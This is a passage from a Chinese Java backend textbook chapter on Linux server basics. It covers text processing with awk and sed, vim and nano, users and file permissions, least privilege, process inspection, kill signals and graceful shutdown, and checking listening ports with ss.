awk '{print $7}' $LOG \| sort \| uniq -c \| sort -rn _# 1. 状态码分布_ awk -F'"' '{print $2}' $LOG \| sort \| uniq -c \| sort -rn \| head -5 _# 2. 访问最多的接口_ awk '{sum += $9} END {printf "requests=%d, avg=%.1f ms\\n", NR, sum / NR}' $LOG _# 3. 平均耗时_ awk '$7 \>= 500 {print substr($2, 14, 5)}' $LOG \| uniq -c _# 4. 每分钟 5xx 次数_

### 运行结果：

 19 200 5 201

 4 409 3 500

 2 404 2 400

 11 POST /api/orders HTTP/1.1 5 GET /actuator/health HTTP/1.1

 3 GET /api/products/1 HTTP/1.1 2 GET /api/products/8 HTTP/1.1

 2 GET /api/products/7 HTTP/1.1 requests=35, avg=28.3 ms

 1 01:27 2 01:28

几个要点：第 2 条用 -F'"' 把分隔符改成双引号，于是 $2 正好是引号里的请求行；第 3 条在每一行累加 $9 ，读完后在 END 里算平均值；第 4 条只处理状态码 ≥ 500 的行， substr($2, 14, 5) 从 \[02/Nov/2026:01:28:00 中取出 01:28 ，按分钟统计错误，这是判断“故障从几点开始”的利器。条件也可 以单独使用， awk '$9 \> 50' $LOG 列出所有超过 50 毫秒的慢请求。

### awk 还能按时间范围截取应用日志。Spring Boot 日志每行以 ISO-8601 时间开头，这种格式的字符串按字 典序比较的结果恰好就是时间先后，所以可以直接比较字符串：

**Shell**

awk '$1 \>= "2026-11-02T01:27:59" && $1 \< "2026-11-02T01:28:01"' logs/minimall.log \\ \| awk '{print $1, $2}'

### 运行结果：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

2026-11-02T01:27:59.608Z ERROR 2026-11-02T01:27:59.728Z WARN

2026-11-02T01:27:59.835Z WARN 2026-11-02T01:27:59.935Z WARN

2026-11-02T01:28:00.035Z WARN 2026-11-02T01:28:00.190Z WARN

2026-11-02T01:28:00.280Z ERROR 2026-11-02T01:28:00.384Z WARN

2026-11-02T01:28:00.481Z INFO

### 这种写法有一个局限：异常堆栈的续行不以时间开头（第一列是 at ），会被过滤掉。要连同堆栈一起看，先 用它确定时间点，再用 grep -A 或 less 查看上下文。

### sed（Stream Editor，流编辑器） 逐行对文本做替换、删除、打印。最常用的是 s/旧/新/ 替换：

**Shell**

sed 's/^server.port=.\*/server.port=9090/' application.properties _# 只预览，不改文件_ sed -i.bak 's/^spring.profiles.active=.\*/spring.profiles.active=prod/' application.properties sed -E 's/(password=).\*/\\1\*\*\*\*\*\*/' application.properties _# 打码后再发给别人_ sed -n '2,3p' application.properties _# 只打印第 2～3 行_

### 运行结果（依次为第 1、3、4 条的输出；第 2 条直接修改文件，没有输出）：

server.port=9090 spring.profiles.active=dev

spring.datasource.password=minimall123 server.port=8080

spring.profiles.active=prod spring.datasource.password=\*\*\*\*\*\*

spring.profiles.active=prod spring.datasource.password=minimall123

不带 -i 时 sed 只把结果打印出来，原文件不变，适合先预览； -i.bak 直接修改文件，同时把原文件保存为 application.properties.bak 。 sed -n '/开始/,/结束/p' 能打印两个模式之间的所有行，但要小心：笔者用 sed -n '/^2026-11-02T01:27:59/,/^2026-11-02T01:28:01/p' 截取日志，因为没有任何一行以 01:28:01 开 头，sed 一直打印到了文件末尾，输出了 221 行。按时间截取还是 awk 更可靠。

### sort 排序： -n 按数值， -r 倒序， -h 按 2K 、 30M 、 1G 这样的大小排序（常与 du -h 搭配）， -t: -k3 以冒号分隔取第 3 列排序。uniq 合并相邻的重复行， -c 在前面加上次数。cut 按分隔符取列： cut -d= -f1 application.properties 取出所有配置项的名字。

### 常见错误 uniq 前面忘了 sort

### 错误写法： printf 'b\\na\\nb\\n' \| uniq -c

### 后果： uniq 只合并相邻的重复行，两个 b 不挨着，统计结果是错的。运行结果：

 1 b 1 a

 1 b

### 正确写法：先 sort 再 uniq -c ，需要按次数排序时最后再接 sort -rn 。这就是本节反复出现的 sort \| uniq -c \| sort -rn 套路。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 50.8 编辑器：vim 生存指南与 nano MUST KNOW

服务器上通常只有终端编辑器。修改配置、写单元文件时，至少要会一种。nano 最简单，vim 几乎每台 Linux 都有（最精简的系统上至少有 `vi` ），而且在没有指定编辑器的机器上（例如 RHEL 系）， `git` `commit` 、 `crontab -e` 默认打开的就是它（Ubuntu 默认打开 nano），所以**必须会 vim 的基本操作**，至少要 知道怎么退出。

### vim 与普通编辑器最大的不同是它有模式（mode）：刚打开时处于普通模式，按键是命令而不是文字，按 `dd` 会删掉一行而不是输入两个 d；要输入文字得先进入插入模式：

### vim 文件名

### 普通模式 Normal

### 按 i、a、o 按 Esc 按冒号或斜杠 Enter 执行或 Esc 取消

### 插入模式 Insert 命令行模式 Command-line

### wq 保存退出，q! 放弃退出

| **操作** | **按键（在普通模式下）** |
| --- | --- |
| 进入插入模式 | `i` 在光标前插入， `a` 在光标后， `o` 在下方新开一行 |
| 回到普通模式 | `Esc` （不确定自己在什么模式时，先按两下 Esc） |
| 保存、退出 | `:w` 保存， `:q` 退出， `:wq` 或 `:x` 保存并退出， `:q!` 不保存强制退出 |
| 搜索 | `/ERROR` 回车向下搜索， `n` 下一个， `N` 上一个 |
| 删除、复制、粘贴 | `dd` 删除（剪切）当前行， `yy` 复制当前行， `p` 粘贴到下一行 |
| 撤销、重做 | `u` 撤销，Ctrl+R 重做 |
| 跳转 | `gg` 到第一行， `G` 到最后一行， `:120` 到第 120 行 |
| 显示行号、批量替换 | `:set nu` ； `:%s/8080/9090/g` 把全文的 8080 换成 9090 |

几个会遇到的提示：改了内容直接 `:q` ，vim 拒绝退出并提示 `E37: No write since last change (add ! to` `override)` ，想保存就 `:wq` ，想放弃就 `:q!` ；没用 sudo 就打开了 `/etc` 下的文件，开始修改时会提示 `W10:` `Warning: Changing a readonly file` ，保存时报 `E45: 'readonly' option is set (add ! to override)` ，强 行 `:w!` 会得到 `E212: Can't open file for writing` 。这时先 `:q!` 退出，再用 `sudoedit` `/etc/systemd/system/minimall.service` （或 `sudo vim ...` ）重新打开。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**nano** 打开后直接就能输入，底部一直显示快捷键， ^ 表示 Ctrl：Ctrl+O 保存（回车确认文件名），Ctrl+X 退出，Ctrl+W 搜索，Ctrl+K 剪切一行，Ctrl+U 粘贴。 `crontab -e` 、 `systemctl edit` 等命令会按环境变量 `EDITOR` 选择编辑器，在 `~/.bashrc` 中写一行 `export EDITOR=vim` （或 `nano` ）即可指定。

**常见错误** **被困在 vim 里** **错误做法**：打开 vim 后直接打字，屏幕上一片混乱；狂按 Ctrl+C、关掉 SSH 窗口。 **后果**：普通模式下字母都是命令，一通乱按可能删除、粘贴了内容；直接关窗口会留下 `.minimall.service.swp` 交换文件，下次打开时出现一大段 “ATTENTION” 提示。 **正确做法**：先按 Esc 回到普通模式，输入 `:q!` 回车，放弃修改、干净退出，然后从头再来。看到 ATTENTION 提示时，确认没有别人在编辑这个文件，按 `D` 删除交换文件即可。

### 50.9 用户与权限 MUST KNOW

### 50.9.1 用户、组、root 与 sudo MUST KNOW

Linux 是多用户系统：每个文件都有一个**属主**和一个**属组**，每个进程都以某个用户的身份运行，能做什么由权 限决定。用户可以属于多个**组（group）**，组用来让一批用户共享权限。 `root` （UID 为 0）是超级用户，不 受权限限制。

**Shell**

`whoami` _# 我是谁_ `id` _# 我的_`  UID `_、主组和所属的所有组_

示例输出（Ubuntu 24.04）：

```
deploy
uid=1000(deploy) gid=1000(deploy) groups=1000(deploy),27(sudo)
```

`deploy` 属于 `sudo` 组，所以可以用 **sudo** 以 root 身份执行单条命令： `sudo systemctl restart minimall` 。 sudo 会要求输入**你自己的**密码，并把每次使用记录在 `/var/log/auth.log` 里，谁在什么时候用 root 做了什 么都有据可查，这正是它比直接登录 root 好的地方。相关写法： `sudo -u minimall jps -l` 以 minimall 用 户身份执行； `sudo -i` 进入 root 的 Shell（用完立刻 `exit` ）。用户信息保存在 `/etc/passwd` ，每行 7 个字 段，以冒号分隔：

```
minimall:x:998:998::/opt/minimall:/usr/sbin/nologin
```

依次是用户名、密码占位（真正的密码哈希在只有 root 能读的 `/etc/shadow` 中）、UID、GID、说明、家目 录、登录 Shell。Ubuntu 上 UID 小于 1000 的是**系统用户**，专门用来运行服务；登录 Shell 为 `/usr/sbin/nologin` 表示它不能登录。50.17.1 节就这样为 MiniMall 创建专用用户：

**Shell**

```
sudo useradd --system --user-group --home-dir /opt/minimall --no-create-home \    --shell /usr/sbin/nologin minimall
```

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**常见错误** **usermod -G 忘了 -a**

**错误写法**： `sudo usermod -G docker deploy` ，想把 deploy 加入 docker 组。

**后果**： `-G` 的含义是“把附加组**设置为**这个列表”，deploy 原来所在的 `sudo` 组被移除了；如果这是唯 一的管理员账号，你从此失去了 sudo 权限。

**正确写法**： `sudo usermod -aG docker deploy` ， `-a` 表示追加（append）。改完要重新登录才生效，用

`id` 确认。

### 50.9.2 读懂 rwx MUST KNOW

`ls -l` 第一列的 10 个字符描述了文件的类型和权限：

**第 1 位：文件类型** - 普通文件， `d` 目录， `l` 符号链接

**第 2～4 位：属主 owner** 例如 `rwx` ：读 4 + 写 2 + 执行 1 = 7

**第 5～7 位：属组 group** 例如 `r-x` ：4 + 0 + 1 = 5

**第 8～10 位：其他人 others** 例如 `---` ：0

以 `-rwxr-x---` 为例，上面四层连起来读就是：普通文件，属主可读写执行（7），属组可读和执行（5），

其他人没有任何权限（0），数字写法为 `750` 。

权限的含义对**文件**和**目录**是不同的，这是初学者最容易混淆的地方：

| **权限** | **对文件** | **对目录** |
| --- | --- | --- |
| `r` （4） | 读取内容 | 列出目录中有哪些文件名（ `ls` ） |
| `w` （2） | 修改内容 | 在目录中创建、删除、重命名文件 |
| `x` （1） | 作为程序执行 | 进入目录（ `cd` ），访问其中的文件 |

示例输出（Ubuntu 24.04）：

```
-rwxr-xr-x 1 root     root         1858 Nov  2 10:20 deploy.sh
-rw-r--r-- 1 root     root     29676186 Nov  2 10:15 minimall-20261102-101500.jar
-rw------- 1 root     root          412 Nov  2 10:05 minimall.envdrwxr-x--- 2 minimall minimall     4096 Nov  2 10:21 logs
```

读法： `deploy.sh` 人人可读可执行，只有 root 能修改，它要通过 sudo 以 root 身份运行，绝不能让应用用 户改得动；jar 人人可读，只有 root 能改，应用能运行自己的代码，却篡改不了它； `minimall.env` 存放密码 和密钥，只有 root 能读写； `logs` 目录只有 minimall 用户能在里面创建文件。系统检查权限时**只看第一个匹** **配的身份**：你是属主就只看属主那三位，即使组权限更宽也不用；不是属主但在属组里，就只看组那三位；都 不是才看最后三位。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**通俗理解** **办公楼的门禁卡** 一栋楼里，房间（目录）的门禁决定你能不能进去（ `x` ）、能不能看到里面有哪些柜子（ `r` ）、能不能 往里搬柜子或搬走柜子（ `w` ）；每个柜子（文件）又有自己的锁，决定能不能翻看（ `r` ）、改动（ `w` ） 里面的东西。进不了房间，柜子的锁再松也碰不到；反过来，能往房间里搬东西的人，可以把别人的柜 子整个搬走，哪怕他打不开那个柜子。

**开发者思维** **为什么我能删掉一个我没有写权限的文件？** 删除文件改变的是**目录**的内容（从目录里去掉一个名字），检查的是目录的 `w` 和 `x` 权限，与文件本身 的权限无关。所以，日志目录给了谁写权限，谁就能删除里面的任何日志。想让大家都能在目录里建文 件、但只能删自己的文件，就要用下面“深入原理”中的粘滞位， `/tmp` 就是这样做的。

### 50.9.3 chmod 与 chown MUST KNOW

`chmod` 修改权限，有两种写法。**数字写法**把每组的 r、w、x 加起来，三组各一位数字：

| **权限** | **含义** | **典型用途** |
| ---: | --- | --- |
| `755` | rwxr-xr-x | 脚本、公开目录 |
| `644` | rw-r--r-- | 普通文件 |
| `750` 、 `640` | 组可读，其他人无权限 | 应用目录、jar |
| `700` 、 `600` | 只有属主能访问 | `~/.ssh` 、私钥、含密码的配置 |

**符号写法**在原权限基础上增减： `u` （属主）、 `g` （属组）、 `o` （其他人）、 `a` （全部），配合 + 、 - 、 = ：

**Shell**

` chmod +x deploy.sh                     `_# 所有人加上执行权限_ ` chmod 750 deploy.sh                    `_# 直接设为_`  rwxr-x--- ` ` chmod g-w,o= minimall.env              `_# 组去掉写权限，其他人清空_

` chmod -R g+rX /opt/minimall/logs       `_# 递归：组可读；大写_`  X  `_只给目录（和已可执行文件）加_`  x ` `sudo` ` chown minimall:minimall app.log               `_# 修改属主和属组_

`sudo` ` chown -R minimall:minimall /opt/minimall/logs    `_# 递归修改目录及其中的一切_

修改属主必须用 sudo，普通用户不能把文件“送给”别人。新建文件的默认权限由 **umask（权限掩码）** 决 定：程序创建普通文件时一般请求 666（ `rw-rw-rw-` ）、创建目录时请求 777，内核再去掉 umask 中列出的 那些位。执行 `umask` 可以看到当前值， `0022` 表示去掉组和其他人的 `w` ，得到文件 644、目录 755； `0002` 只去掉其他人的 `w` ，得到 664、775（Ubuntu 上普通用户的默认值就是它）。由 systemd 启动的服务默认 是 `0022` ，可以在单元文件中用 `UMask=` 修改。umask 只会去掉权限、不会增加权限，所以用编辑器或 `touch` 新建的脚本默认没有 `x` ，要自己 `chmod +x` 。

**深入原理** **三个特殊权限位 ADVANCED**

- **粘滞位（sticky bit）**： `ls -ld /tmp` 显示 `drwxrwxrwt` ，末尾的 `t` 表示人人可在其中建文件，但只 能删除自己的文件。
- **setuid**： `ls -l /usr/bin/passwd` 显示 `-rwsr-xr-x` ， `s` 表示无论谁执行，进程都以文件属主 root 的身份运行，普通用户因此能修改只有 root 才能写的 `/etc/shadow` 。它是一把双刃剑，系统会忽略 脚本上的 setuid，你也不应该给自己的程序设置它。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**setgid** 用在目录上时，其中新建的文件自动继承目录的属组，适合多人协作的共享目录。 数字写法中它们是第四位（最前面的一位）： `chmod 1777` 是粘滞位， `chmod 4755` 是 setuid。

### 50.9.4 为什么不要用 root 运行应用 MUST KNOW

**开发者思维** **sudo java -jar 能跑，为什么不行？**

1. **爆炸半径**：应用一旦出现远程代码执行漏洞（2021 年的 Log4Shell 就是例子），攻击者拿到的是运 行应用的那个用户的权限。用 root 运行，等于把整台服务器交了出去；用 minimall 运行，攻击者 只能读到 minimall 能读的文件、写入 `logs` 这样的少数目录。这也是 `/opt/minimall` 本身、jar 和 部署脚本都属于 root 的原因：如果 minimall 能修改以 root 身份执行的 `deploy.sh` ，或者能在 `bin` 所在的目录里改名、替换文件，攻击者就能借下一次部署拿到 root。
2. **误操作半径**：一个写错路径的清理任务，以 minimall 身份运行最多删掉自己的文件，以 root 运行 可以删掉整个系统。
3. **留下权限地雷**：用 root 启动过一次， `logs/` 里就多了属主为 root 的日志文件，之后换回 minimall 用户运行，写日志时就会 `Permission denied` （下面的调试训练）。

这就是**最小权限原则（Principle of Least Privilege）**：每个进程只拥有完成工作所必需的最少权限。 代价只是多建一个用户、多写一行 `User=minimall` ，没有任何理由不做。需要监听 80、443 这样 1024 以下的特权端口时，也不要用 root 跑 Java，而是让 Nginx 监听 80/443 再转发给 8080（第 52 章）。

**调试训练** **Permission denied 的两种面孔** **现象（Symptom）**：① 上传的部署脚本无法执行；② 服务以 minimall 用户启动后， `logs/minimall.log` 不再更新。

**错误信息（Error Message）**：示例输出（Ubuntu 24.04）：

```
deploy@minimall-dev:/opt/minimall$ ./deploy.sh minimall.jar-bash: ./deploy.sh: Permission denied
```

第二种情况应用照常启动，但 `journalctl -u minimall` 中有 Logback 打印的状态错误。示例输出（这 行报错的格式已在 Git Bash 中实测，Linux 上括号里的原因是 `Permission denied` ，长行已折行）：

```
|-ERROR in ch.qos.logback.core.rolling.RollingFileAppender[FILE] -    openFile(/opt/minimall/logs/minimall.log,true) call failed.
    java.io.FileNotFoundException: /opt/minimall/logs/minimall.log (Permission denied)
```

**可能原因（Possible Causes）**：1. 文件没有 `x` 权限（scp 上传、Windows 拷来的文件通常没有）；

2. 文件或目录的属主不对；3. 某一级父目录缺少 `x` 权限，进不去。 **排查过程（Investigation）**：1. `ls -l deploy.sh` 看到 `-rw-r--r--` ，没有 x；2. `ls -l logs/` 看到 `minimall.log` 的属主是 `root` ，原来之前有人用 `sudo java -jar` 手动启动过；3. 对任意路径， `namei` `-l /opt/minimall/logs/minimall.log` 会逐级列出每一层目录的权限，哪一层缺 `x` 一目了然。 **根本原因（Root Cause）**：① 脚本没有执行权限；② 以 root 身份创建的日志文件，minimall 用户无 权写入。笔者实测发现，日志文件打不开时 Spring Boot **并不会启动失败**，只是放弃写文件、继续往控 制台输出，所以这种问题常常表现为“应用在跑，日志文件却停在了某个时间点”。 **修复（Fix）**：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作 **Shell**

` chmod +x deploy.sh                                    `_# 或者直接_`  bash deploy.sh ` `sudo` `chown -R minimall:minimall /opt/minimall/logs`

```
sudo systemctl restart minimall
```

**预防（Prevention）**：永远不要用 root 手动启动应用，需要临时手动运行时用 `sudo -u minimall` `java -jar ...` ；部署脚本在复制文件后显式设置权限（50.16.3 节），只把需要写入的目录交给应用用 户（50.17.1 节）。

### 50.10 进程 MUST KNOW

### 50.10.1 进程是什么 MUST KNOW

第 3.1.2 节讲过：程序是磁盘上的文件，**进程（Process）** 是程序运行起来的实例，操作系统为它分配内存和 CPU 时间。每个进程有一个唯一的 **PID**（进程号），记录着是谁启动了它（**PPID**，父进程号），以哪个用户 的身份运行，以及当前的状态。一个 Spring Boot 应用就是一个 java 进程，里面有几十个线程（Tomcat 的 请求线程、GC 线程、连接池线程……）。

### 50.10.2 ps：进程快照 MUST KNOW

`ps` 打印**此刻**的进程列表，两种风格的写法都很常见： `ps aux` （BSD 风格）和 `ps -ef` （System V 风格）。 示例输出（Ubuntu 24.04，长行已截断）：

```
deploy@minimall-dev:~$ ps aux | head -n 1; ps aux | grep [j]ava
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
minimall    4321  1.6 10.3 3768436 412880 ?      Ssl  10:21   0:21 /usr/bin/java -Xms256m ...deploy@minimall-dev:~$ ps -ef | grep [m]inimall
UID          PID    PPID  C STIME TTY          TIME CMD
minimall    4321       1  1 10:21 ?        00:00:21 /usr/bin/java -Xms256m -Xmx512m -XX:+E...
```

| **列** | **含义** |
| --- | --- |
| `USER` / `UID` 、 `PID` 、`PPID` | 运行用户、进程号、父进程号（由 systemd 启动的服务，父进程是 1 号进程） |
| `%CPU` 、 `%MEM` | CPU 与内存占用百分比 |
| `VSZ` 、 `RSS` | 虚拟内存与**实际占用的物理内存**，单位 KB；看内存用 RSS |
| `TTY` | 关联的终端， ? 表示没有终端（后台服务） |
| `STAT` | 状态： `R` 运行， `S` 睡眠（等待事件）， `D` 不可中断等待（通常是磁盘 IO）， `Z` 僵尸， `T` 暂停；`l` 多线程， `s` 会话首进程 |
| `START` 、 `TIME` | 启动时刻、累计占用的 CPU 时间 |

`grep [j]ava` 是个小技巧：如果写成 `grep java` ， `grep java` 这条命令本身的命令行里也含有 java，会出现 在结果里； `[j]ava` 这个正则仍然匹配 “java”，但 grep 自己的命令行里是 “\[j\]ava”，不会被匹配到。更 省事的办法是 `pgrep` ： `pgrep -af minimall.jar` 直接打印匹配进程的 PID 和完整命令行。想看某个进程的特 定信息，用 `-o` 自选列： `ps -o pid,user,rss,etime,cmd -p 4321` ，其中 `etime` 是进程已经运行了多久，能 一眼看出它是不是刚刚重启过。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 50.10.3 top 与 htop：实时观察 MUST KNOW

`top` 每隔几秒刷新一次，最适合回答“现在是谁在吃 CPU、吃内存”。示例输出（Ubuntu 24.04，节选）：

```
top - 10:31:52 up 3 days,  2:11,  1 user,  load average: 0.08, 0.12, 0.10Tasks: 112 total,   1 running, 111 sleeping,   0 stopped,   0 zombie
%Cpu(s):  1.3 us,  0.7 sy,  0.0 ni, 97.8 id,  0.2 wa,  0.0 hi,  0.0 si,  0.0 stMiB Mem :   3915.4 total,    712.5 free,   1630.2 used,   1849.6 buff/cache
MiB Swap:      0.0 total,      0.0 free,      0.0 used.   2285.2 avail Mem    PID USER      PR  NI    VIRT    RES    SHR S  %CPU  %MEM     TIME+ COMMAND
   4321 minimall  20   0 3768436 412880  28640 S   1.0  10.3   0:21.45 java   1203 mysql     20   0 2415280 398112  36864 S   0.7   9.9   3:02.17 mysqld
```

- **load average**：最近 1、5、15 分钟平均有多少个进程在运行或等待运行（Linux 还把处于 `D` 状态、等 待磁盘 IO 的进程算在内）。拿它和 CPU 核数比较，4 核机器上长期超过 4 说明系统忙不过来： `us` 、 `sy` 高是 CPU 不够， `wa` 高则是在等磁盘。
- **%Cpu(s)**： `us` 用户程序， `sy` 内核， `id` 空闲， `wa` 等待磁盘 IO（高说明磁盘是瓶颈）， `st` 被虚拟化平 台“偷走”的时间（云服务器超卖时会高）。
- **MiB Mem**：看 `avail Mem` （还能分配给新程序的内存），而不是 `free` ；50.15 节解释。 运行中的常用按键： `P` 按 CPU 排序， `M` 按内存排序， `1` 展开每个 CPU 核， `k` 输入 PID 结束进程， `q` 退 出。 `htop` （ `sudo apt install htop` ）是彩色、可以用方向键操作的增强版。Java 应用 CPU 飙高时的经典排 查链路是： `top` 找到 CPU 最高的 java 进程 → `top -H -p 4321` 列出这个进程中各线程的 CPU 占用，记下 最忙的线程号 → `jstack 4321` 生成线程转储，按线程号找到对应线程看它在执行什么代码。JDK 21 的线程 转储中线程号以十进制显示（形如 `"http-nio-8080-exec-3" #45 [4335] daemon ... nid=4335` ）， `top -H` 给出的线程号可以直接搜索，例如 `jstack 4321 | grep -A 20 'nid=4335 '` ；把线程号用 `printf '%x\n'` 转 成十六进制再搜索，是 JDK 17 及更早版本的做法，网上的老文章大多还是这样写的（第 15.10.3 节）。

### 50.10.4 信号与 kill：-15 还是 -9 MUST KNOW

`kill` 的本职是向进程发送**信号（Signal）**，信号是操作系统通知进程“发生了某件事”的机制，不一定意味 着杀死：

| **信号** | **编号** | **谁会发送** | **Java 进程的反应** |
| --- | ---: | --- | --- |
| `SIGHUP` | 1 | 终端断开 | 执行关闭钩子后退出（所以需要 `nohup` 让它忽略这个信号） |
| `SIGINT` | 2 | 按 Ctrl+C | 执行关闭钩子后退出 |
| `SIGQUIT` | 3 | `kill -3` | **不退出**，把线程转储打印到标准输出 |
| `SIGKILL` | 9 | `kill -9` | 无法捕获，内核立即终止进程 |
| `SIGTERM` | 15 | `kill` （默认）、 `systemctl stop` | 执行关闭钩子后退出，退出码 143 |

| Java 后端开发完整自学教材 · 第四卷 |  |  | 第 50 章 Linux 基础与服务器操作 |
| --- | --- | --- | --- |
|  | kill -15 PID | kill -9 PID |  |
|  | 发送 SIGTERM | 发送 SIGKILL |  |

### 内核立即终止进程

### JVM 执行关闭钩子

### 代码没有机会执行

### Spring 优雅停机 请求中断、事务回滚

### 不再接收新请求 缓冲区数据丢失

### 等待进行中的请求完成 默认最多 30 秒

### 关闭连接池、刷出日志

### 进程退出 退出码 143

### Spring Boot 3.4 起默认开启优雅停机（Graceful Shutdown）。下面是笔者通过 Actuator 的 shutdown

### 端点触发关闭时的真实日志；用 kill -15 时，第一、三、四条日志的线程名是 SpringApplicationShutdownHook ，其余完全相同。运行结果（长行已折行）：

2026-11-02T01:29:21.271Z INFO 69768 --- \[minimall\] \[Thread-1\] o.s.b.w.e.tomcat.GracefulShutdown : Commencing graceful shutdown. Waiting for active requests to complete

2026-11-02T01:29:21.280Z INFO 69768 --- \[minimall\] \[tomcat-shutdown\] o.s.b.w.e.tomcat.GracefulShutdown : Graceful shutdown complete 2026-11-02T01:29:21.286Z INFO 69768 --- \[minimall\] \[Thread-1\] com.zaxxer.hikari.HikariDataSource : HikariPool-1 - Shutdown initiated... 2026-11-02T01:29:21.295Z INFO 69768 --- \[minimall\] \[Thread-1\] com.zaxxer.hikari.HikariDataSource : HikariPool-1 - Shutdown completed.

### JVM 收到 SIGTERM 后以 128 + 15 = 143 作为退出码；被 SIGKILL 杀死的进程，Shell 和容器报告的退出码 是 128 + 9 = 137 （第 51 章分析容器退出码时还会遇到）。

| Java 后端开发完整自学教材 · 第四卷 |  | 第 50 章 Linux 基础与服务器操作 |
| --- | --- | --- |
| **开发者思维** | **为什么不能一上来就 kill -9？** |  |
| `kill -9` 不给进程任何机会：正在处理的下单请求被拦腰截断，客户端收到连接重置；还没刷到磁盘的 |  |  |

日志丢失，偏偏是出事前最关键的那几行；事务虽然会被数据库回滚，但调用到一半的第三方接口（例 如已经扣了款）不会回滚；已经从 RabbitMQ 取出、还没确认的消息会被重新投递（第 47 章的幂等就 是为此准备的）。

正确顺序是：先 `kill PID` （即 -15），给它 30 秒左右；仍然不退出，先用 `kill -3 PID` 或 `jstack` `PID` 留下线程转储，看看它卡在哪里，最后才 `kill -9` 。用 systemd 管理的服务，统一用 `systemctl` `stop` ，它自动执行“先 SIGTERM、超时再 SIGKILL”。

### 50.10.5 前台、后台与 nohup MUST KNOW

在终端里直接执行 `java -jar app/minimall.jar` ，应用运行在**前台**：终端被它占住，按 Ctrl+C 就停止，关掉 SSH 窗口它也跟着退出（终端断开时进程收到 SIGHUP）。几种让它在后台运行的方式：

**Shell**

` java -jar app/minimall.jar &           `_# 末尾加 &：后台运行，终端可以继续用_ ` jobs -l                                `_# 列出当前_`  Shell  `_的后台任务_

` fg %1                                  `_# 把_`  1  `_号任务调回前台_ _# 前台运行时按_`  Ctrl+Z  `_暂停它，再输入_`  bg  `_让它在后台继续运行_

` nohup java -jar app/minimall.jar > console.log 2>&1 &    `_# 忽略_`  SIGHUP `_，退出登录后仍运行_

示例输出（Ubuntu 24.04）：

```
deploy@minimall-dev:/opt/minimall$ nohup java -jar app/minimall.jar > console.log 2>&1 &[1] 4321
deploy@minimall-dev:/opt/minimall$ jobs -l
[1]+  4321 Running                 nohup java -jar app/minimall.jar > console.log 2>&1 &
```

`[1]` 是任务号， `4321` 是 PID。**nohup** 让进程忽略 SIGHUP，退出登录后它仍然运行；从终端交互启动时， `console.log` 的第一行会是 `nohup: ignoring input` ，这是 nohup 在说明它把标准输入从终端断开了，不是 错误。 `nohup ... &` 适合临时验证，**不适合生产**：进程崩溃不会自动重启，服务器重启后不会自动启动，日 志要自己管，还很容易被误用 root 启动。生产环境用 50.12 节的 systemd。需要在服务器上长时间运行交互 式任务时，可以了解一下终端复用工具 `tmux` 。

### 50.10.6 jps：只列 Java 进程 MUST KNOW

第 15.10.1 节介绍过 `jps` ，它只列出 Java 进程，并显示主类或 jar 名，比 `ps` 更直接。运行结果（同一台机 器上的其他 Java 进程已省略）：

```
$ jps -l
```

`-l` 显示完整的 jar 路径或主类名， `-v` 显示 JVM 参数，用来确认线上进程到底带着哪些 `-Xmx` 、 `-D` 参数。 两个前提要记住： `jps` 、 `jcmd` 、 `jstack` 属于 JDK，只装了 JRE 的服务器上没有（50.13 节）；它们只能完 整地看到**与自己同一个用户**的 Java 进程（换成别的用户执行，要么看不到，要么显示 `process information`

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

`unavailable` ），应用以 minimall 身份运行，你就要 `sudo -u minimall jps -l` 。用 `deploy` 身份执行 `jps` ，只看到 `Jps` 自己，并不说明应用没在运行。

### 50.11 端口与网络 MUST KNOW

第 2.11 节从客户端的视角介绍过网络排查工具。登录到服务器上以后，视角换成了服务器自己：我在监听哪 些端口？谁占着 8080？我能连上数据库吗？外面的请求进得来吗？

### 50.11.1 ss、netstat、lsof：本机在监听什么 MUST KNOW

**ss（socket statistics）** 是现代 Linux 查看网络连接的标准工具，Ubuntu 默认安装。最常用的组合 - `tlnp` ： `t` 只看 TCP， `l` 只看监听状态， `n` 用数字显示地址和端口（不做反向解析）， `p` 显示进程。查看其 他用户进程的信息需要 sudo。示例输出（Ubuntu 24.04，节选，列间空白有压缩）：

```
deploy@minimall-dev:~$ sudo ss -tlnp
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      151        127.0.0.1:3306      0.0.0.0:*    users:(("mysqld",pid=1203,fd=24))LISTEN 0      100                *:8080            *:*    users:(("java",pid=4321,fd=9))
```

完整输出里通常还有 SSH（22 端口）和 `systemd-resolved` （ `127.0.0.53:53` ，本机的 DNS 缓存）等系统服 务。

重点看 **Local Address** 和 **Process** 两列。 `users:(("java",pid=4321,fd=9))` 说明 8080 被 PID 为 4321 的 java 进程占用。监听地址决定了谁能连进来（第 2.3.5 节）：

| **显示** | **含义** | **谁能访问** |
| --- | --- | --- |
| `127.0.0.1:3306` | 只监听回环地址 | 只有本机。Ubuntu 上 apt 安装的 MySQL 默认如此；Java 应用只监听 127.0.0.1 时显示为 `[::ffff:127.0.0.1]:8080` |
| `0.0.0.0:8080` | 监听所有 IPv4 网卡 | 本机和外部 |
| `*:8080` 或`[::]:8080` | 监听所有网卡（IPv6 套接字，通常同时接收 IPv4） | 本机和外部；Java 应用默认显示成这样 |

监听状态下的 `Send-Q` 是**连接等待队列（backlog）** 的上限：Tomcat 默认 `accept-count` 为 100，所以 java 那一行是 100。除了监听， `ss` 也能看已经建立的连接，例如应用到 MySQL 有几条连接（ `-H` 不打印表 头）：

**Shell**

```
ss -Htn state established '( dport = :3306 )' | wc -l
```

HikariCP 连接池默认保持 10 条连接，所以正常情况下输出 10；如果这个数字一直在涨，或者大量连接处于 `CLOSE_WAIT` ，就要检查连接泄漏（第 2.11.5 节的状态表）。

老教程里常见的 **netstat** 属于 net-tools 包，Ubuntu 24.04 默认没有安装（ `sudo apt install net-` `tools` ）。 `sudo netstat -tlnp` 的作用与 `ss -tlnp` 相同，只是输出格式不同：

```
